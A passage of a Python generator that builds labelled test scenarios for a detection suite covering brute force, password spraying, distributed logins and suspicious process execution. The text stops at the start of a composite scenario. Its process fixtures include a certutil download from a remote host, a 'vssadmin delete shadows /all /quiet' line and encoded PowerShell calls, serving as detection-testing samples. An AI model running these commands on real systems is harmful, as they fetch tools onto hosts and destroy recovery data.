"""Deterministic scenario generator for TraceProof detection validation suite.

Generates comprehensive labeled validation datasets across all registered rules:
- AUTH-001 (Suspicious Authentication Sequence)
- AUTH-002 (Password Spraying Indicator)
- AUTH-003 (Distributed Authentication Attempts)
- PROC-001 (Suspicious Process Execution)
- Multi-rule Composite & Clean Baselines
"""

import json
from pathlib import Path
from typing import Any, Dict, List


def make_event(
    event_id: str,
    timestamp: str,
    event_type: str = "authentication",
    action: str = "login",
    status: str = "failure",
    user: str = "test_user",
    source_ip: str = "192.168.1.100",
    destination_ip: str = "10.0.0.1",
    source_port: int = 54321,
    destination_port: int = 443,
    severity: str = "low",
    details: Dict[str, Any] = None,
) -> Dict[str, Any]:
    """Helper to construct raw event dict with realistic defaults."""
    ev = {
        "event_id": event_id,
        "timestamp": timestamp,
        "event_type": event_type,
        "action": action,
        "status": status,
        "user": user,
        "source_ip": source_ip,
        "destination_ip": destination_ip,
        "source_port": source_port,
        "destination_port": destination_port,
        "severity": severity,
        "details": details or {},
    }
    return ev


def build_scenarios() -> List[Dict[str, Any]]:
    scenarios: List[Dict[str, Any]] = []

    # =========================================================================
    # RULE AUTH-001: Suspicious Authentication Sequence (Brute Force -> Success)
    # Thresholds: >= 5 failures within <= 60s, then success within <= 300s
    # =========================================================================

    # AUTH-001-POS-01: Positive
    scenarios.append({
        "scenario_id": "AUTH-001-POS-01",
        "name": "AUTH-001 Classic Brute Force with Success",
        "description": "5 consecutive failed logins within 40 seconds followed by 1 successful login 50 seconds later for the same user and source IP.",
        "target_rule": "AUTH-001",
        "scenario_type": "positive",
        "expected_rule_ids": ["AUTH-001"],
        "events": [
            make_event("ev-auth1-p1", "2026-10-26T10:00:00Z", user="alice", source_ip="192.168.1.100", status="failure"),
            make_event("ev-auth1-p2", "2026-10-26T10:00:10Z", user="alice", source_ip="192.168.1.100", status="failure"),
            make_event("ev-auth1-p3", "2026-10-26T10:00:20Z", user="alice", source_ip="192.168.1.100", status="failure"),
            make_event("ev-auth1-p4", "2026-10-26T10:00:30Z", user="alice", source_ip="192.168.1.100", status="failure"),
            make_event("ev-auth1-p5", "2026-10-26T10:00:40Z", user="alice", source_ip="192.168.1.100", status="failure"),
            make_event("ev-auth1-p6", "2026-10-26T10:01:30Z", user="alice", source_ip="192.168.1.100", status="success", severity="informational"),
        ],
    })

    # AUTH-001-NEG-01: Negative (Failures only, no success)
    scenarios.append({
        "scenario_id": "AUTH-001-NEG-01",
        "name": "AUTH-001 Repeated Failures Without Success",
        "description": "5 failed logins within 40 seconds without any subsequent successful authentication. Must not trigger AUTH-001.",
        "target_rule": "AUTH-001",
        "scenario_type": "negative",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth1-n1", "2026-10-26T10:00:00Z", user="bob", source_ip="192.168.1.101", status="failure"),
            make_event("ev-auth1-n2", "2026-10-26T10:00:10Z", user="bob", source_ip="192.168.1.101", status="failure"),
            make_event("ev-auth1-n3", "2026-10-26T10:00:20Z", user="bob", source_ip="192.168.1.101", status="failure"),
            make_event("ev-auth1-n4", "2026-10-26T10:00:30Z", user="bob", source_ip="192.168.1.101", status="failure"),
            make_event("ev-auth1-n5", "2026-10-26T10:00:40Z", user="bob", source_ip="192.168.1.101", status="failure"),
        ],
    })

    # AUTH-001-NEAR-01: Near-miss (4 failures instead of 5, then success)
    scenarios.append({
        "scenario_id": "AUTH-001-NEAR-01",
        "name": "AUTH-001 Four Failures Before Success (Sub-threshold)",
        "description": "4 failed logins followed by a success. One failure below the required minimum threshold of 5.",
        "target_rule": "AUTH-001",
        "scenario_type": "near_miss",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth1-nm1", "2026-10-26T10:00:00Z", user="charlie", source_ip="192.168.1.102", status="failure"),
            make_event("ev-auth1-nm2", "2026-10-26T10:00:10Z", user="charlie", source_ip="192.168.1.102", status="failure"),
            make_event("ev-auth1-nm3", "2026-10-26T10:00:20Z", user="charlie", source_ip="192.168.1.102", status="failure"),
            make_event("ev-auth1-nm4", "2026-10-26T10:00:30Z", user="charlie", source_ip="192.168.1.102", status="failure"),
            make_event("ev-auth1-nm5", "2026-10-26T10:01:00Z", user="charlie", source_ip="192.168.1.102", status="success", severity="informational"),
        ],
    })

    # AUTH-001-BOUND-EXACT: Exact Boundary (failures span exactly 60.0s, success exactly 300.0s later)
    scenarios.append({
        "scenario_id": "AUTH-001-BOUND-EXACT",
        "name": "AUTH-001 Exact Window Boundary Match",
        "description": "5 failures spanning exactly 60.0s (10:00:00 to 10:01:00), followed by success exactly 300.0s after the 5th failure (10:06:00). Must trigger AUTH-001.",
        "target_rule": "AUTH-001",
        "scenario_type": "exact_boundary",
        "expected_rule_ids": ["AUTH-001"],
        "events": [
            make_event("ev-auth1-be1", "2026-10-26T10:00:00Z", user="david", source_ip="192.168.1.103", status="failure"),
            make_event("ev-auth1-be2", "2026-10-26T10:00:15Z", user="david", source_ip="192.168.1.103", status="failure"),
            make_event("ev-auth1-be3", "2026-10-26T10:00:30Z", user="david", source_ip="192.168.1.103", status="failure"),
            make_event("ev-auth1-be4", "2026-10-26T10:00:45Z", user="david", source_ip="192.168.1.103", status="failure"),
            make_event("ev-auth1-be5", "2026-10-26T10:01:00Z", user="david", source_ip="192.168.1.103", status="failure"),
            make_event("ev-auth1-be6", "2026-10-26T10:06:00Z", user="david", source_ip="192.168.1.103", status="success", severity="informational"),
        ],
    })

    # AUTH-001-BOUND-OUT: Outside Window (failures span 61.0s > 60s)
    scenarios.append({
        "scenario_id": "AUTH-001-BOUND-OUT",
        "name": "AUTH-001 Failure Window Exceeded (61s)",
        "description": "5 failures spanning 61.0s (10:00:00 to 10:01:01), exceeding the 60s failure window threshold. Must not trigger.",
        "target_rule": "AUTH-001",
        "scenario_type": "outside_window",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth1-bo1", "2026-10-26T10:00:00Z", user="eve", source_ip="192.168.1.104", status="failure"),
            make_event("ev-auth1-bo2", "2026-10-26T10:00:15Z", user="eve", source_ip="192.168.1.104", status="failure"),
            make_event("ev-auth1-bo3", "2026-10-26T10:00:30Z", user="eve", source_ip="192.168.1.104", status="failure"),
            make_event("ev-auth1-bo4", "2026-10-26T10:00:45Z", user="eve", source_ip="192.168.1.104", status="failure"),
            make_event("ev-auth1-bo5", "2026-10-26T10:01:01Z", user="eve", source_ip="192.168.1.104", status="failure"),
            make_event("ev-auth1-bo6", "2026-10-26T10:01:30Z", user="eve", source_ip="192.168.1.104", status="success", severity="informational"),
        ],
    })

    # AUTH-001-MALFORMED-01: Malformed input (3 valid failures + 2 malformed records)
    scenarios.append({
        "scenario_id": "AUTH-001-MALFORMED-01",
        "name": "AUTH-001 Malformed Events Mixed With Valid Logins",
        "description": "3 valid failures mixed with 2 malformed records (invalid IP, missing timestamp), followed by success. Parser discards invalid events leaving only 3 valid failures, which is below the threshold.",
        "target_rule": "AUTH-001",
        "scenario_type": "malformed",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth1-m1", "2026-10-26T10:00:00Z", user="frank", source_ip="192.168.1.105", status="failure"),
            {"event_id": "ev-auth1-bad1", "timestamp": "2026-10-26T10:00:05Z", "event_type": "authentication", "action": "login", "status": "failure", "user": "frank", "source_ip": "999.999.999.999"},
            make_event("ev-auth1-m2", "2026-10-26T10:00:10Z", user="frank", source_ip="192.168.1.105", status="failure"),
            {"event_id": "ev-auth1-bad2", "timestamp": "", "event_type": "authentication", "action": "login", "status": "failure", "user": "frank", "source_ip": "192.168.1.105"},
            make_event("ev-auth1-m3", "2026-10-26T10:00:20Z", user="frank", source_ip="192.168.1.105", status="failure"),
            make_event("ev-auth1-m4", "2026-10-26T10:01:00Z", user="frank", source_ip="192.168.1.105", status="success", severity="informational"),
        ],
    })

    # AUTH-001-BENIGN-01: Benign human mistyped password
    scenarios.append({
        "scenario_id": "AUTH-001-BENIGN-01",
        "name": "AUTH-001 Benign Human Mistyped Password",
        "description": "1 initial failed login followed immediately by a successful authentication by a legitimate user. Must not trigger.",
        "target_rule": "AUTH-001",
        "scenario_type": "benign_lookalike",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth1-bg1", "2026-10-26T10:00:00Z", user="grace", source_ip="192.168.1.106", status="failure"),
            make_event("ev-auth1-bg2", "2026-10-26T10:00:12Z", user="grace", source_ip="192.168.1.106", status="success", severity="informational"),
        ],
    })

    # =========================================================================
    # RULE AUTH-002: Password Spraying Indicator
    # Thresholds: >= 5 distinct usernames from same source IP within <= 300s
    # =========================================================================

    # AUTH-002-POS-01: Positive
    scenarios.append({
        "scenario_id": "AUTH-002-POS-01",
        "name": "AUTH-002 Password Spraying Across 5 Accounts",
        "description": "Single external source IP generates failed logins across 5 distinct usernames within 80 seconds.",
        "target_rule": "AUTH-002",
        "scenario_type": "positive",
        "expected_rule_ids": ["AUTH-002"],
        "events": [
            make_event("ev-auth2-p1", "2026-10-26T10:00:00Z", user="adm_alpha", source_ip="198.51.100.25", status="failure"),
            make_event("ev-auth2-p2", "2026-10-26T10:00:20Z", user="adm_beta", source_ip="198.51.100.25", status="failure"),
            make_event("ev-auth2-p3", "2026-10-26T10:00:40Z", user="adm_gamma", source_ip="198.51.100.25", status="failure"),
            make_event("ev-auth2-p4", "2026-10-26T10:01:00Z", user="adm_delta", source_ip="198.51.100.25", status="failure"),
            make_event("ev-auth2-p5", "2026-10-26T10:01:20Z", user="adm_epsilon", source_ip="198.51.100.25", status="failure"),
        ],
    })

    # AUTH-002-NEG-01: Negative (5 failures against same username, not a spray)
    scenarios.append({
        "scenario_id": "AUTH-002-NEG-01",
        "name": "AUTH-002 Single User Repeat Failures",
        "description": "5 failed logins from single IP all targeting the same username. Distinct user count is 1 < 5, so AUTH-002 must not fire.",
        "target_rule": "AUTH-002",
        "scenario_type": "negative",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth2-n1", "2026-10-26T10:00:00Z", user="single_user", source_ip="198.51.100.26", status="failure"),
            make_event("ev-auth2-n2", "2026-10-26T10:00:10Z", user="single_user", source_ip="198.51.100.26", status="failure"),
            make_event("ev-auth2-n3", "2026-10-26T10:00:20Z", user="single_user", source_ip="198.51.100.26", status="failure"),
            make_event("ev-auth2-n4", "2026-10-26T10:00:30Z", user="single_user", source_ip="198.51.100.26", status="failure"),
            make_event("ev-auth2-n5", "2026-10-26T10:00:40Z", user="single_user", source_ip="198.51.100.26", status="failure"),
        ],
    })

    # AUTH-002-NEAR-01: Near-miss (4 distinct usernames instead of 5)
    scenarios.append({
        "scenario_id": "AUTH-002-NEAR-01",
        "name": "AUTH-002 Four Distinct Accounts Spray (Sub-threshold)",
        "description": "Failed logins against 4 distinct accounts from the same source IP within 60s. One account below threshold of 5.",
        "target_rule": "AUTH-002",
        "scenario_type": "near_miss",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth2-nm1", "2026-10-26T10:00:00Z", user="usr1", source_ip="198.51.100.27", status="failure"),
            make_event("ev-auth2-nm2", "2026-10-26T10:00:20Z", user="usr2", source_ip="198.51.100.27", status="failure"),
            make_event("ev-auth2-nm3", "2026-10-26T10:00:40Z", user="usr3", source_ip="198.51.100.27", status="failure"),
            make_event("ev-auth2-nm4", "2026-10-26T10:01:00Z", user="usr4", source_ip="198.51.100.27", status="failure"),
        ],
    })

    # AUTH-002-BOUND-EXACT: Exact Boundary (5 distinct users spanning exactly 300.0s)
    scenarios.append({
        "scenario_id": "AUTH-002-BOUND-EXACT",
        "name": "AUTH-002 Exact 300s Window Boundary",
        "description": "5 distinct users failed from the same IP spanning exactly 300.0 seconds (10:00:00 to 10:05:00). Must trigger AUTH-002.",
        "target_rule": "AUTH-002",
        "scenario_type": "exact_boundary",
        "expected_rule_ids": ["AUTH-002"],
        "events": [
            make_event("ev-auth2-be1", "2026-10-26T10:00:00Z", user="spray_u1", source_ip="198.51.100.28", status="failure"),
            make_event("ev-auth2-be2", "2026-10-26T10:01:00Z", user="spray_u2", source_ip="198.51.100.28", status="failure"),
            make_event("ev-auth2-be3", "2026-10-26T10:02:00Z", user="spray_u3", source_ip="198.51.100.28", status="failure"),
            make_event("ev-auth2-be4", "2026-10-26T10:03:00Z", user="spray_u4", source_ip="198.51.100.28", status="failure"),
            make_event("ev-auth2-be5", "2026-10-26T10:05:00Z", user="spray_u5", source_ip="198.51.100.28", status="failure"),
        ],
    })

    # AUTH-002-BOUND-OUT: Outside Window (5 distinct users spanning 305s > 300s)
    scenarios.append({
        "scenario_id": "AUTH-002-BOUND-OUT",
        "name": "AUTH-002 Window Exceeded (305s)",
        "description": "5 distinct accounts failed from same IP spanning 305 seconds (10:00:00 to 10:05:05). No 300s sliding window contains 5 distinct users.",
        "target_rule": "AUTH-002",
        "scenario_type": "outside_window",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth2-bo1", "2026-10-26T10:00:00Z", user="out_u1", source_ip="198.51.100.29", status="failure"),
            make_event("ev-auth2-bo2", "2026-10-26T10:01:00Z", user="out_u2", source_ip="198.51.100.29", status="failure"),
            make_event("ev-auth2-bo3", "2026-10-26T10:02:00Z", user="out_u3", source_ip="198.51.100.29", status="failure"),
            make_event("ev-auth2-bo4", "2026-10-26T10:03:00Z", user="out_u4", source_ip="198.51.100.29", status="failure"),
            make_event("ev-auth2-bo5", "2026-10-26T10:05:05Z", user="out_u5", source_ip="198.51.100.29", status="failure"),
        ],
    })

    # AUTH-002-MALFORMED-01: Malformed input (missing user field)
    scenarios.append({
        "scenario_id": "AUTH-002-MALFORMED-01",
        "name": "AUTH-002 Missing User Fields in Spray Attempt",
        "description": "5 failed login events, but 2 contain empty or missing user fields. Only 3 valid usernames parse, which is below the threshold.",
        "target_rule": "AUTH-002",
        "scenario_type": "malformed",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth2-m1", "2026-10-26T10:00:00Z", user="val_u1", source_ip="198.51.100.30", status="failure"),
            {"event_id": "ev-auth2-bad1", "timestamp": "2026-10-26T10:00:10Z", "event_type": "authentication", "action": "login", "status": "failure", "user": "", "source_ip": "198.51.100.30"},
            make_event("ev-auth2-m2", "2026-10-26T10:00:20Z", user="val_u2", source_ip="198.51.100.30", status="failure"),
            {"event_id": "ev-auth2-bad2", "timestamp": "2026-10-26T10:00:30Z", "event_type": "authentication", "action": "login", "status": "failure", "source_ip": "198.51.100.30"},
            make_event("ev-auth2-m3", "2026-10-26T10:00:40Z", user="val_u3", source_ip="198.51.100.30", status="failure"),
        ],
    })

    # AUTH-002-BENIGN-01: Benign independent workstation login failures
    scenarios.append({
        "scenario_id": "AUTH-002-BENIGN-01",
        "name": "AUTH-002 Independent Morning Failures Across Workstations",
        "description": "5 distinct users fail logins at 09:00 AM, but each connects from their own distinct corporate workstation IP. No single IP has > 1 failure.",
        "target_rule": "AUTH-002",
        "scenario_type": "benign_lookalike",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth2-bg1", "2026-10-26T09:00:01Z", user="emp_anna", source_ip="10.0.1.11", status="failure"),
            make_event("ev-auth2-bg2", "2026-10-26T09:00:05Z", user="emp_brian", source_ip="10.0.1.12", status="failure"),
            make_event("ev-auth2-bg3", "2026-10-26T09:00:10Z", user="emp_carol", source_ip="10.0.1.13", status="failure"),
            make_event("ev-auth2-bg4", "2026-10-26T09:00:15Z", user="emp_derek", source_ip="10.0.1.14", status="failure"),
            make_event("ev-auth2-bg5", "2026-10-26T09:00:20Z", user="emp_elena", source_ip="10.0.1.15", status="failure"),
        ],
    })

    # =========================================================================
    # RULE AUTH-003: Distributed Authentication Attempts
    # Thresholds: >= 5 failures, >= 3 distinct source IPs, same user, within <= 300s
    # =========================================================================

    # AUTH-003-POS-01: Positive
    scenarios.append({
        "scenario_id": "AUTH-003-POS-01",
        "name": "AUTH-003 Distributed Attack on Corporate Executive",
        "description": "Targeted account 'svc_backup' targeted with 6 failed logins from 4 distinct source IPs within 120 seconds.",
        "target_rule": "AUTH-003",
        "scenario_type": "positive",
        "expected_rule_ids": ["AUTH-003"],
        "events": [
            make_event("ev-auth3-p1", "2026-10-26T10:00:00Z", user="svc_backup", source_ip="203.0.113.10", status="failure"),
            make_event("ev-auth3-p2", "2026-10-26T10:00:20Z", user="svc_backup", source_ip="203.0.113.20", status="failure"),
            make_event("ev-auth3-p3", "2026-10-26T10:00:40Z", user="svc_backup", source_ip="203.0.113.30", status="failure"),
            make_event("ev-auth3-p4", "2026-10-26T10:01:00Z", user="svc_backup", source_ip="203.0.113.40", status="failure"),
            make_event("ev-auth3-p5", "2026-10-26T10:01:20Z", user="svc_backup", source_ip="203.0.113.10", status="failure"),
            make_event("ev-auth3-p6", "2026-10-26T10:02:00Z", user="svc_backup", source_ip="203.0.113.20", status="failure"),
        ],
    })

    # AUTH-003-NEG-01: Negative (5 failures against 5 different users, not distributed on one account)
    scenarios.append({
        "scenario_id": "AUTH-003-NEG-01",
        "name": "AUTH-003 Failures Across Multiple Different Accounts",
        "description": "5 failed logins from 5 distinct IPs, but each targets a different username. Single user count = 1, so AUTH-003 must not fire.",
        "target_rule": "AUTH-003",
        "scenario_type": "negative",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth3-n1", "2026-10-26T10:00:00Z", user="user_1", source_ip="203.0.113.51", status="failure"),
            make_event("ev-auth3-n2", "2026-10-26T10:00:10Z", user="user_2", source_ip="203.0.113.52", status="failure"),
            make_event("ev-auth3-n3", "2026-10-26T10:00:20Z", user="user_3", source_ip="203.0.113.53", status="failure"),
            make_event("ev-auth3-n4", "2026-10-26T10:00:30Z", user="user_4", source_ip="203.0.113.54", status="failure"),
            make_event("ev-auth3-n5", "2026-10-26T10:00:40Z", user="user_5", source_ip="203.0.113.55", status="failure"),
        ],
    })

    # AUTH-003-NEAR-01: Near-miss (5 failures but from only 2 distinct IPs)
    scenarios.append({
        "scenario_id": "AUTH-003-NEAR-01",
        "name": "AUTH-003 Two IPs Repeated Attempts (Sub-threshold IPs)",
        "description": "5 failed logins against single user 'target_nm' from only 2 distinct source IPs. Distinct IP threshold requires >= 3.",
        "target_rule": "AUTH-003",
        "scenario_type": "near_miss",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth3-nm1", "2026-10-26T10:00:00Z", user="target_nm", source_ip="203.0.113.61", status="failure"),
            make_event("ev-auth3-nm2", "2026-10-26T10:00:15Z", user="target_nm", source_ip="203.0.113.62", status="failure"),
            make_event("ev-auth3-nm3", "2026-10-26T10:00:30Z", user="target_nm", source_ip="203.0.113.61", status="failure"),
            make_event("ev-auth3-nm4", "2026-10-26T10:00:45Z", user="target_nm", source_ip="203.0.113.62", status="failure"),
            make_event("ev-auth3-nm5", "2026-10-26T10:01:00Z", user="target_nm", source_ip="203.0.113.61", status="failure"),
        ],
    })

    # AUTH-003-BOUND-EXACT: Exact Boundary (5 failures from 3 distinct IPs spanning exactly 300.0s)
    scenarios.append({
        "scenario_id": "AUTH-003-BOUND-EXACT",
        "name": "AUTH-003 Exact 300s Window Boundary",
        "description": "5 failed logins against 'target_bound' from 3 distinct IPs spanning exactly 300.0s (10:00:00 to 10:05:00). Must trigger AUTH-003.",
        "target_rule": "AUTH-003",
        "scenario_type": "exact_boundary",
        "expected_rule_ids": ["AUTH-003"],
        "events": [
            make_event("ev-auth3-be1", "2026-10-26T10:00:00Z", user="target_bound", source_ip="203.0.113.71", status="failure"),
            make_event("ev-auth3-be2", "2026-10-26T10:01:00Z", user="target_bound", source_ip="203.0.113.72", status="failure"),
            make_event("ev-auth3-be3", "2026-10-26T10:02:00Z", user="target_bound", source_ip="203.0.113.73", status="failure"),
            make_event("ev-auth3-be4", "2026-10-26T10:03:00Z", user="target_bound", source_ip="203.0.113.71", status="failure"),
            make_event("ev-auth3-be5", "2026-10-26T10:05:00Z", user="target_bound", source_ip="203.0.113.72", status="failure"),
        ],
    })

    # AUTH-003-BOUND-OUT: Outside Window (span = 305s > 300s)
    scenarios.append({
        "scenario_id": "AUTH-003-BOUND-OUT",
        "name": "AUTH-003 Window Exceeded (305s)",
        "description": "5 failed logins against 'target_out' from 3 distinct IPs spanning 305 seconds (10:00:00 to 10:05:05). Outside the 300s sliding window.",
        "target_rule": "AUTH-003",
        "scenario_type": "outside_window",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth3-bo1", "2026-10-26T10:00:00Z", user="target_out", source_ip="203.0.113.81", status="failure"),
            make_event("ev-auth3-bo2", "2026-10-26T10:01:00Z", user="target_out", source_ip="203.0.113.82", status="failure"),
            make_event("ev-auth3-bo3", "2026-10-26T10:02:00Z", user="target_out", source_ip="203.0.113.83", status="failure"),
            make_event("ev-auth3-bo4", "2026-10-26T10:03:00Z", user="target_out", source_ip="203.0.113.81", status="failure"),
            make_event("ev-auth3-bo5", "2026-10-26T10:05:05Z", user="target_out", source_ip="203.0.113.82", status="failure"),
        ],
    })

    # AUTH-003-MALFORMED-01: Malformed input (invalid IP strings)
    scenarios.append({
        "scenario_id": "AUTH-003-MALFORMED-01",
        "name": "AUTH-003 Invalid IP Formatting in Distributed Burst",
        "description": "5 failure events where 2 events have corrupted IP strings. Parser drops invalid events, leaving only 2 distinct valid IPs.",
        "target_rule": "AUTH-003",
        "scenario_type": "malformed",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth3-m1", "2026-10-26T10:00:00Z", user="target_mal", source_ip="203.0.113.91", status="failure"),
            {"event_id": "ev-auth3-bad1", "timestamp": "2026-10-26T10:00:10Z", "event_type": "authentication", "action": "login", "status": "failure", "user": "target_mal", "source_ip": "not_an_ip"},
            make_event("ev-auth3-m2", "2026-10-26T10:00:20Z", user="target_mal", source_ip="203.0.113.92", status="failure"),
            {"event_id": "ev-auth3-bad2", "timestamp": "2026-10-26T10:00:30Z", "event_type": "authentication", "action": "login", "status": "failure", "user": "target_mal", "source_ip": "1.2.3.4.5"},
            make_event("ev-auth3-m3", "2026-10-26T10:00:40Z", user="target_mal", source_ip="203.0.113.91", status="failure"),
        ],
    })

    # AUTH-003-BENIGN-01: Benign dual-device mobile/office login failures hours apart
    scenarios.append({
        "scenario_id": "AUTH-003-BENIGN-01",
        "name": "AUTH-003 Benign Dual-Location Human Activity",
        "description": "User fails 1 login from office IP at 08:00 AM, and 1 login from home mobile connection at 02:00 PM. Far outside window and well below count.",
        "target_rule": "AUTH-003",
        "scenario_type": "benign_lookalike",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-auth3-bg1", "2026-10-26T08:00:00Z", user="remote_user", source_ip="203.0.113.101", status="failure"),
            make_event("ev-auth3-bg2", "2026-10-26T14:00:00Z", user="remote_user", source_ip="198.51.100.102", status="failure"),
        ],
    })

    # =========================================================================
    # RULE PROC-001: Suspicious Command-Line Indicator
    # Indicators: powershell -encodedcommand, -encodedcommand, certutil -urlcache, vssadmin delete shadows
    # =========================================================================

    # PROC-001-POS-01: Positive PowerShell Encoded Command
    scenarios.append({
        "scenario_id": "PROC-001-POS-01",
        "name": "PROC-001 Obfuscated PowerShell Execution",
        "description": "PowerShell executed with -EncodedCommand parameter to bypass command-line inspection.",
        "target_rule": "PROC-001",
        "scenario_type": "positive",
        "expected_rule_ids": ["PROC-001"],
        "events": [
            make_event(
                "ev-proc-p1",
                "2026-10-26T10:00:00Z",
                event_type="process",
                action="execute",
                status="success",
                user="sysadmin",
                source_ip="192.168.1.50",
                severity="medium",
                details={"command_line": "powershell.exe -NoProfile -NonInteractive -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA...", "process_name": "powershell.exe"},
            ),
        ],
    })

    # PROC-001-POS-02: Positive Certutil Ingress Tool Transfer
    scenarios.append({
        "scenario_id": "PROC-001-POS-02",
        "name": "PROC-001 Certutil Ingress Tool Transfer",
        "description": "Certutil executed with -urlcache and -split to download an external file from a remote host.",
        "target_rule": "PROC-001",
        "scenario_type": "positive",
        "expected_rule_ids": ["PROC-001"],
        "events": [
            make_event(
                "ev-proc-p2",
                "2026-10-26T10:02:00Z",
                event_type="process",
                action="execute",
                status="success",
                user="service_acc",
                source_ip="192.168.1.51",
                severity="medium",
                details={"command_line": "certutil.exe -urlcache -split -f http://staging.internal/update.bin update.bin", "process_name": "certutil.exe"},
            ),
        ],
    })

    # PROC-001-POS-03: Positive Vssadmin Shadow Deletion
    scenarios.append({
        "scenario_id": "PROC-001-POS-03",
        "name": "PROC-001 Volume Shadow Copy Deletion",
        "description": "Vssadmin executed with delete shadows to inhibit system recovery.",
        "target_rule": "PROC-001",
        "scenario_type": "positive",
        "expected_rule_ids": ["PROC-001"],
        "events": [
            make_event(
                "ev-proc-p3",
                "2026-10-26T10:04:00Z",
                event_type="process",
                action="execute",
                status="success",
                user="root_admin",
                source_ip="192.168.1.52",
                severity="medium",
                details={"command_line": "vssadmin delete shadows /all /quiet", "process_name": "vssadmin.exe"},
            ),
        ],
    })

    # PROC-001-NEG-01: Negative Benign Processes
    scenarios.append({
        "scenario_id": "PROC-001-NEG-01",
        "name": "PROC-001 Standard Benign Process Execution",
        "description": "Standard benign processes (notepad.exe, calc.exe) executed without suspicious flags. Must not trigger.",
        "target_rule": "PROC-001",
        "scenario_type": "negative",
        "expected_rule_ids": [],
        "events": [
            make_event(
                "ev-proc-n1",
                "2026-10-26T10:00:00Z",
                event_type="process",
                action="execute",
                status="success",
                user="developer",
                source_ip="192.168.1.60",
                severity="low",
                details={"command_line": "notepad.exe C:\\Users\\developer\\notes.txt", "process_name": "notepad.exe"},
            ),
            make_event(
                "ev-proc-n2",
                "2026-10-26T10:00:05Z",
                event_type="process",
                action="execute",
                status="success",
                user="developer",
                source_ip="192.168.1.60",
                severity="low",
                details={"command_line": "calc.exe", "process_name": "calc.exe"},
            ),
        ],
    })

    # PROC-001-NEAR-01: Near-miss (PowerShell script execution without encoded command)
    scenarios.append({
        "scenario_id": "PROC-001-NEAR-01",
        "name": "PROC-001 Unencoded PowerShell Script Execution",
        "description": "PowerShell execution invoking a standard .ps1 script with ExecutionPolicy Bypass. Contains powershell keyword but no encoded command.",
        "target_rule": "PROC-001",
        "scenario_type": "near_miss",
        "expected_rule_ids": [],
        "events": [
            make_event(
                "ev-proc-nm1",
                "2026-10-26T10:00:00Z",
                event_type="process",
                action="execute",
                status="success",
                user="deploy_agent",
                source_ip="192.168.1.61",
                severity="low",
                details={"command_line": "powershell.exe -ExecutionPolicy Bypass -File C:\\build\\deploy.ps1", "process_name": "powershell.exe"},
            ),
        ],
    })

    # PROC-001-BOUND-EXACT: Exact Boundary (case variation of encodedcommand)
    scenarios.append({
        "scenario_id": "PROC-001-BOUND-EXACT",
        "name": "PROC-001 Lowercase EncodedCommand Boundary Match",
        "description": "Case-insensitive indicator match on '-encodedcommand' in command line.",
        "target_rule": "PROC-001",
        "scenario_type": "exact_boundary",
        "expected_rule_ids": ["PROC-001"],
        "events": [
            make_event(
                "ev-proc-be1",
                "2026-10-26T10:00:00Z",
                event_type="process",
                action="execute",
                status="success",
                user="operator",
                source_ip="192.168.1.62",
                severity="medium",
                details={"command_line": "powershell.exe -encodedcommand dGVzdA==", "process_name": "powershell.exe"},
            ),
        ],
    })

    # PROC-001-BOUND-OUT: Outside / Non-matching utility flag (certutil -dump)
    scenarios.append({
        "scenario_id": "PROC-001-BOUND-OUT",
        "name": "PROC-001 Certutil Certificate Dump Operation",
        "description": "Certutil executed for valid PKI administrative purpose (dumping certificate metadata), omitting suspicious -urlcache parameter.",
        "target_rule": "PROC-001",
        "scenario_type": "outside_window",
        "expected_rule_ids": [],
        "events": [
            make_event(
                "ev-proc-bo1",
                "2026-10-26T10:00:00Z",
                event_type="process",
                action="execute",
                status="success",
                user="pki_admin",
                source_ip="192.168.1.63",
                severity="low",
                details={"command_line": "certutil.exe -dump corporate_root.crt", "process_name": "certutil.exe"},
            ),
        ],
    })

    # PROC-001-MALFORMED-01: Malformed process event (missing command_line)
    scenarios.append({
        "scenario_id": "PROC-001-MALFORMED-01",
        "name": "PROC-001 Process Event Missing Command-Line Field",
        "description": "Process creation event with empty details dictionary lacking command_line key. Rule handles missing fields gracefully without alerting or crashing.",
        "target_rule": "PROC-001",
        "scenario_type": "malformed",
        "expected_rule_ids": [],
        "events": [
            make_event(
                "ev-proc-m1",
                "2026-10-26T10:00:00Z",
                event_type="process",
                action="execute",
                status="success",
                user="qa_user",
                source_ip="192.168.1.64",
                severity="low",
                details={},
            ),
        ],
    })

    # PROC-001-BENIGN-01: Benign developer command-line tools
    scenarios.append({
        "scenario_id": "PROC-001-BENIGN-01",
        "name": "PROC-001 Standard Developer Shell Commands",
        "description": "Benign software development executions (git status, python -m pytest).",
        "target_rule": "PROC-001",
        "scenario_type": "benign_lookalike",
        "expected_rule_ids": [],
        "events": [
            make_event(
                "ev-proc-bg1",
                "2026-10-26T10:00:00Z",
                event_type="process",
                action="execute",
                status="success",
                user="dev_lead",
                source_ip="192.168.1.65",
                severity="low",
                details={"command_line": "git.exe status", "process_name": "git.exe"},
            ),
            make_event(
                "ev-proc-bg2",
                "2026-10-26T10:00:05Z",
                event_type="process",
                action="execute",
                status="success",
                user="dev_lead",
                source_ip="192.168.1.65",
                severity="low",
                details={"command_line": "python.exe -m pytest -v", "process_name": "python.exe"},
            ),
        ],
    })

    # =========================================================================
    # COMPOSITE & BASELINE SCENARIOS
    # =========================================================================

    # COMPOSITE-POS-01: Multi-rule detection (Password Spray followed by Ingress Tool Transfer)
    scenarios.append({
        "scenario_id": "COMPOSITE-POS-01",
        "name": "COMPOSITE Password Spray and Certutil Tool Download",
        "description": "Attacker sprays passwords across 5 accounts from 198.51.100.200 (triggers AUTH-002), followed by downloading an executable via certutil -urlcache (triggers PROC-001).",
        "target_rule": "COMPOSITE",
        "scenario_type": "positive",
        "expected_rule_ids": ["AUTH-002", "PROC-001"],
        "events": [
